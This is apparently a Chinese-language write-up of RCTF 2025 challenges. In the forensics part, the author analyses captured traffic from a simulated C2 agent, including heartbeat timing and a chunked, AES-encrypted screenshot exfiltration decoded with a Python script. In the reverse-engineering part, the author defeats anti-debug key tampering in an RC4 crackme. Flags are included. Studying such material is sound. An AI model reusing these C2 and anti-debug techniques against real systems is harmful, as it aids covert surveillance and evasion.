![](https://img.dkdun.cn/v1/2025/12/974f17ca16f4c6fc.png)

```bash
spawn whoami
```

### Challenge 2: The Heartbeat

```vbnet
Thor's attacks were chaotic—random intervals, sporadic bursts, the rhythm of fury. But Loki's agent operated with cold precision.

Buried in the noise, the agent sent regular heartbeats back to its master, each pulse proving it remained alive and obedient. These signals followed a steady cadence, mechanical and unwavering.

Find the pattern. Find the pulse.

Question: How many seconds passed between each heartbeat of Loki's agent?

Flag Format: integer (e.g., 30)
```

查找每次攻击的间隔，AI 一把梭了

![](https://img.dkdun.cn/v1/2025/12/49c69221241fdc71.png)

```
10
```

### Challenge 3: The Heart of Iron

```awk
"Every warrior has a heart that drives them. For mortals, it beats with blood. For machines, it pulses with silicon and electricity. Loki, ever curious, sought to know the very core of Thor's weapon—the processor that powers his digital fortress."

During his infiltration, Loki commanded his agent to enumerate the environment, cataloging every detail of Thor's system. Among the mundane variables and paths, one piece of information reveals the machine's very identity—its processor, the beating heart of computation.

Like a smith examining the forge that created a sword, Loki identified the specific metal and make of Thor's processor.

**Question:** What processor model powers Thor's machine?

**Flag Format:** Complete_Processor_Model_String (e.g., Intel64 Family 6 Model 85 Stepping 4, GenuineIntel
```

找机器 CPU，解密密文

![](https://img.dkdun.cn/v1/2025/12/82df6bc8ad78d1ac.png)

```apache
Intel64 Family 6 Model 191 Stepping 2, GenuineIntel
```

### Challenge 4: Odin’s Eye

```awk
"Odin sacrificed his eye to drink from Mimir's well and gain wisdom. Loki needs no such sacrifice—he simply steals the sight of others."

In the final moments before vanishing, Loki commanded his agent to capture what Thor's own eyes were seeing—a snapshot of the screen, frozen in time. Within this stolen image lies evidence of Thor's own weapons, the very tools he was using to hunt Loki.

The irony is exquisite: Thor's scanner, visible on his own screen, was documented by the very enemy he sought to find.

**Question:** According to the screenshot Loki exfiltrated, which vulnerability scanning tool was Thor running at that moment?

**Flag Format:** ToolGithubRepoName (e.g., if the tool's repository is https://github.com/user/AwesomeTool, answer AwesomeTool)
```

找截图使用的工具，从 2786 数据流在对数据进行分片传输，一共 15 片

![](https://img.dkdun.cn/v1/2025/12/6ee4b01f61bfab68.png)

导出数据进行拼接

```python
import re, base64, json
from Crypto.Cipher import AES

CHUNK_FILE = "chunks.txt"
OUT_IMG_PREFIX = "result"
KEY_B64 = "VdmEJO6SDkVWYkSQD4dPfLnvkmqRUCvrELipO14dfVs="
IV_B64  = "EjureNfe2IA6jFEZEih84w=="

raw = open(CHUNK_FILE,"r",encoding="utf8",errors="ignore").read()
chunks = re.findall(r"message=([A-Za-z0-9_\-]+)", raw)
b64url = "".join(chunks)
b64 = b64url.replace("-","+").replace("_","/")
b64 += "=" * ((4 - len(b64)%4) %4)
hex_text = base64.b64decode(b64).decode().strip()
cipher_bytes = bytes.fromhex(hex_text)

key = base64.b64decode(KEY_B64)
iv  = base64.b64decode(IV_B64)
plain = AES.new(key,AES.MODE_CBC,iv).decrypt(cipher_bytes)
plain = plain[:-plain[-1]]

obj = json.loads(plain.decode("utf8"))
img_bytes = base64.b64decode(obj["result"])

if img_bytes[:2] == b"\xff\xd8":
    ext = ".jpg"
elif img_bytes[:8] == b"\x89PNG\r\n\x1a\n":
    ext = ".png"
else:
    ext = ".bin"

open(OUT_IMG_PREFIX+ext,"wb").write(img_bytes)
print("OK ->", OUT_IMG_PREFIX+ext)
```

![](https://img.dkdun.cn/v1/2025/12/db445c3003c61f8b.png)

```ebnf
TscanPlus
```

flag

```gcode
RCTF{Wh1l3_Th0r_Struck_L1ghtn1ng_L0k1_St0l3_Th3_Thr0n3}
```

# Reverse

## chaos

点击就送

```dust
RCTF{AntiDbg_KeyM0d_2025_R3v3rs3}
```

## chaos2

这里有花指令，全部 nop 掉重新识别函数

![](https://img.dkdun.cn/v1/2025/12/c7657f1bfd8c3c82.png)

```c
// positive sp value has been detected, the output may be wrong!
int __usercall sub_40151C@<eax>(int a1@<ebp>)
{
  char v2; // [esp-10h] [ebp-10h]

  *(_DWORD *)(a1 - 136) = dword_404018;
  *(_DWORD *)(a1 - 404) = EnumUILanguagesA(UILanguageEnumProc, 0, 0);
  *(_DWORD *)(a1 - 400) = dword_40440C;
  *(_BYTE *)(a1 - 132) = 15;
  *(_BYTE *)(a1 - 131) = 26;
  *(_BYTE *)(a1 - 130) = -118;
  *(_BYTE *)(a1 - 129) = 90;
  *(_BYTE *)(a1 - 128) = 34;
  *(_BYTE *)(a1 - 127) = -85;
  *(_BYTE *)(a1 - 126) = 30;
  *(_BYTE *)(a1 - 125) = 99;
  *(_BYTE *)(a1 - 124) = 25;
  *(_BYTE *)(a1 - 123) = 90;
  *(_BYTE *)(a1 - 122) = -121;
  *(_BYTE *)(a1 - 121) = -14;
  *(_BYTE *)(a1 - 120) = -26;
  *(_BYTE *)(a1 - 119) = -23;
  *(_BYTE *)(a1 - 118) = -41;
  *(_BYTE *)(a1 - 117) = -47;
  *(_BYTE *)(a1 - 116) = -105;
  *(_BYTE *)(a1 - 115) = -7;
  *(_BYTE *)(a1 - 114) = -8;
  *(_BYTE *)(a1 - 113) = 50;
  *(_BYTE *)(a1 - 112) = 91;
  *(_BYTE *)(a1 - 111) = -34;
  *(_BYTE *)(a1 - 110) = 45;
  *(_BYTE *)(a1 - 109) = -42;
  *(_BYTE *)(a1 - 108) = -93;
  *(_BYTE *)(a1 - 107) = 79;
  *(_BYTE *)(a1 - 106) = 126;
  *(_BYTE *)(a1 - 105) = -53;
  *(_BYTE *)(a1 - 104) = 97;
  *(_BYTE *)(a1 - 103) = -78;
  *(_BYTE *)(a1 - 102) = 63;
  *(_BYTE *)(a1 - 101) = -65;
  *(_BYTE *)(a1 - 100) = -73;
  *(_BYTE *)(a1 - 99) = 27;
  *(_BYTE *)(a1 - 98) = 10;
  *(_BYTE *)(a1 - 97) = -124;
  *(_BYTE *)(a1 - 96) = -77;
  *(_BYTE *)(a1 - 95) = -76;
  *(_BYTE *)(a1 - 94) = -34;
  *(_BYTE *)(a1 - 93) = 3;
  *(_BYTE *)(a1 - 92) = 70;
  *(_BYTE *)(a1 - 91) = 123;
  *(_BYTE *)(a1 - 90) = -125;
  *(_BYTE *)(a1 - 89) = -16;
  *(_BYTE *)(a1 - 88) = -60;
  *(_BYTE *)(a1 - 87) = -77;
  *(_BYTE *)(a1 - 86) = -85;
  *(_BYTE *)(a1 - 85) = 123;
  *(_BYTE *)(a1 - 84) = 41;
  *(_BYTE *)(a1 - 83) = -68;
  *(_BYTE *)(a1 - 82) = 31;
  *(_BYTE *)(a1 - 81) = -2;
  *(_BYTE *)(a1 - 80) = -118;
  *(_BYTE *)(a1 - 79) = 121;
  *(_BYTE *)(a1 - 78) = 38;
  *(_BYTE *)(a1 - 77) = -38;
  *(_BYTE *)(a1 - 76) = 8;
  *(_BYTE *)(a1 - 75) = 1;
  *(_BYTE *)(a1 - 74) = -123;
  *(_BYTE *)(a1 - 73) = 102;
  *(_BYTE *)(a1 - 72) = 125;
  *(_BYTE *)(a1 - 71) = -69;
  *(_BYTE *)(a1 - 70) = -18;
  *(_BYTE *)(a1 - 69) = 15;
  *(_BYTE *)(a1 - 68) = -119;
  *(_BYTE *)(a1 - 67) = 89;
  *(_BYTE *)(a1 - 66) = -44;
  *(_BYTE *)(a1 - 65) = 95;
  *(_BYTE *)(a1 - 64) = -84;
  *(_BYTE *)(a1 - 63) = 24;
  *(_BYTE *)(a1 - 62) = -82;
  *(_BYTE *)(a1 - 61) = 11;
  *(_BYTE *)(a1 - 60) = 78;
  *(_BYTE *)(a1 - 59) = -16;
  *(_BYTE *)(a1 - 58) = -73;
  *(_BYTE *)(a1 - 57) = 5;
  *(_BYTE *)(a1 - 56) = 92;
  *(_BYTE *)(a1 - 55) = -127;
  *(_BYTE *)(a1 - 54) = 4;
  *(_BYTE *)(a1 - 53) = -97;
  *(_BYTE *)(a1 - 52) = -92;
  *(_BYTE *)(a1 - 51) = 28;
  *(_BYTE *)(a1 - 50) = 93;
  *(_BYTE *)(a1 - 49) = -96;
  *(_BYTE *)(a1 - 48) = -71;
  *(_BYTE *)(a1 - 47) = 7;
  *(_BYTE *)(a1 - 46) = -110;
  *(_BYTE *)(a1 - 45) = 92;
  *(_BYTE *)(a1 - 44) = -118;
  *(_BYTE *)(a1 - 43) = 83;
  *(_BYTE *)(a1 - 42) = -13;
  *(_BYTE *)(a1 - 41) = -1;
  *(_BYTE *)(a1 - 40) = -9;
  *(_BYTE *)(a1 - 39) = -89;
  *(_BYTE *)(a1 - 38) = -35;
  *(_BYTE *)(a1 - 37) = 46;
  *(_BYTE *)(a1 - 36) = -26;
  *(_BYTE *)(a1 - 35) = -19;
  *(_BYTE *)(a1 - 34) = 15;
  *(_BYTE *)(a1 - 33) = 119;
  *(_BYTE *)(a1 - 32) = 44;
  *(_BYTE *)(a1 - 31) = 74;
  *(_BYTE *)(a1 - 30) = 34;
  *(_BYTE *)(a1 - 29) = -15;
  *(_BYTE *)(a1 - 28) = 54;
  *(_BYTE *)(a1 - 27) = 79;
  *(_BYTE *)(a1 - 26) = -89;
  *(_BYTE *)(a1 - 25) = -18;
  *(_BYTE *)(a1 - 24) = 13;
  *(_BYTE *)(a1 - 23) = -42;
  *(_BYTE *)(a1 - 22) = 4;
  *(_BYTE *)(a1 - 21) = 115;
  *(_BYTE *)(a1 - 20) = 85;
  *(_BYTE *)(a1 - 19) = 94;
  *(_BYTE *)(a1 - 18) = 62;
  *(_BYTE *)(a1 - 17) = -109;
  *(_BYTE *)(a1 - 16) = -92;
  *(_BYTE *)(a1 - 15) = 52;
  *(_BYTE *)(a1 - 14) = 41;
  *(_BYTE *)(a1 - 13) = 103;
  *(_BYTE *)(a1 - 12) = -4;
  *(_BYTE *)(a1 - 11) = 35;
  *(_BYTE *)(a1 - 10) = 121;
  *(_BYTE *)(a1 - 9) = 25;
  *(_BYTE *)(a1 - 8) = -40;
  *(_BYTE *)(a1 - 7) = -55;
  *(_BYTE *)(a1 - 6) = 43;
  *(_BYTE *)(a1 - 5) = -49;
  sub_4017D0(a1 - 396, *(_DWORD *)(a1 - 400), 128);
  sub_4018A0(a1 - 396, a1 - 132, 128);
  sub_401050("your flag is %s", a1 + 124);
  sub_401050(asc_40321C, v2);
  getchar();
  return 0;
}

char __cdecl sub_4017D0(int a1, int a2, unsigned int a3)
{
  char result; // al
  char v4; // [esp+0h] [ebp-10h]
  int v5; // [esp+4h] [ebp-Ch]
  int v6; // [esp+8h] [ebp-8h]
  unsigned int i; // [esp+Ch] [ebp-4h]
  unsigned int j; // [esp+Ch] [ebp-4h]

  v5 = 0;
  LOBYTE(v6) = 0;
  result = a1;
  *(a1 + 257) = 0;
  *(a1 + 256) = 0;
  for ( i = 0; i < 0x100; ++i )
  {
    result = i + a1;
    *(i + a1) = i;
  }
  for ( j = 0; j < 0x100; ++j )
  {
    v4 = *(j + a1);
    v6 = (v6 + v4 + *(v5 + a2));
    *(j + a1) = *(v6 + a1);
    result = v4;
    *(v6 + a1) = v4;
    if ( ++v5 >= a3 )
      v5 = 0;
  }
  return result;
}

char __cdecl sub_4018A0(int a1, _BYTE *a2, int a3)
{
  char result; // al
  char v5; // [esp+4h] [ebp-14h]
  char v6; // [esp+8h] [ebp-10h]
  int v7; // [esp+Ch] [ebp-Ch]
  int v8; // [esp+10h] [ebp-8h]

  LOBYTE(v8) = *(a1 + 256);
  LOBYTE(v7) = *(a1 + 257);
  while ( a3-- )
  {
    v8 = (v8 + 1);
    v6 = *(v8 + a1);
    v7 = (v6 + v7);
    v5 = *(v7 + a1);
    *(v8 + a1) = v5;
    *(v7 + a1) = v6;
    *a2++ ^= *(a1 + (v5 + v6));
  }
  *(a1 + 256) = v8;
  result = v7;
  *(a1 + 257) = v7;
  return result;
}
```

RC4 加密，dword_404018 是 RC4 的密钥，但是其实是错误的

```
.data:0040401C aFlagTh1sflagls db 'flag:{Th1sflaglsG00ds}',0
```

往上翻可以发现这里有几处代码在对密钥进行修改

```c
int __usercall sub_1D123D@<eax>(int a1@<ebp>)
{
  int result; // eax

  *(a1 - 16) = GetCurrentProcess();
  result = (*(a1 + 8))(*(a1 - 16));
  dword_1D4408 = 14;
  if ( !*(a1 - 8) )
    *(dword_1D4408 + dword_1D440C) = 'I';
  return result;
}

int __usercall sub_1D13DD@<eax>(int a1@<ebp>)
{
  int result; // eax

  *(a1 - 16) = GetCurrentProcess();
  result = (*(a1 + 8))(*(a1 - 16));
  dword_1D4408 = 18;
  if ( *(a1 - 8) == 1 )
    *(dword_1D4408 + dword_1D440C) = 'o';
  return result;
}

// positive sp value has been detected, the output may be wrong!
int __usercall sub_1D10CD@<eax>(int a1@<ebp>)
{
  *(a1 - 5) = 1;
  *(a1 - 5) = NtCurrentPeb()->BeingDebugged;
  sub_1D1440();
  dword_1D4408 = 8;
  if ( !*(a1 - 5) )
    *(dword_1D4408 + dword_1D440C) = 'i';
  return *(a1 - 12);
}
```

可以反推正确密钥是 flag:{ThisflagIsGoods}，并且有 0x80 个密钥可以用 0 补全所以脚本如下

```python
def ksa_rc4(key_full_128):
    S = list(range(256))
    v5 = 0
    j  = 0
    for i in range(256):
        # j = (j + S[i] + key[v5]) & 0xFF
        j = (j + S[i] + key_full_128[v5]) & 0xFF
        S[i], S[j] = S[j], S[i]
        v5 += 1
        if v5 >= 128:
            v5 = 0
    return S

def prga_rc4(S, n_bytes):
    i = 0
    j = 0
    ks = []
    for _ in range(n_bytes):
        i = (i + 1) & 0xFF
        j = (j + S[i]) & 0xFF
        S[i], S[j] = S[j], S[i]
        ks.append(S[(S[i] + S[j]) & 0xFF])
    return ks

def rc4_decrypt(cipher_bytes, key_string):
    k = list(key_string.encode('ascii'))
    assert len(k) <= 128
    key_full = k + [0] * (128 - len(k))

    S = ksa_rc4(key_full)
    ks = prga_rc4(S, len(cipher_bytes))

    plain = bytes([c ^ k for c, k in zip(cipher_bytes, ks)])
    return plain

cipher_signed = [
  15,26,-118,90,34,-85,30,99,25,90,-121,-14,-26,-23,-41,-47,-105,-7,-8,50,91,-34,45,-42,-93,79,126,-53,97,-78,63,-65,-73,27,10,-124,-77,-76,-34,3,70,123,-125,-16,-60,-77,-85,123,41,-68,31,-2,-118,121,38,-38,8,1,-123,102,125,-69,-18,15,-119,89,-44,95,-84,24,-82,11,78,-16,-73,5,92,-127,4,-97,-92,28,93,-96,-71,7,-110,92,-118,83,-13,-1,-9,-89,-35,46,-26,-19,15,119,44,74,34,-15,54,79,-89,-18,13,-42,4,115,85,94,62,-109,-92,52,41,103,-4,35,121,25,-40,-55,43,-49
]

cipher = bytes([(x + 256) % 256 for x in cipher_signed])

key = "flag:{ThisflagIsGoods}"
plain = rc4_decrypt(cipher, key)

print("Plain :", plain.rstrip(b"\x00").decode('utf-8', errors='replace'))
```

解得 flag

```apache
RCTF{AntiDbg_Reversing_2025_v2.0_Ch4llenge}
```
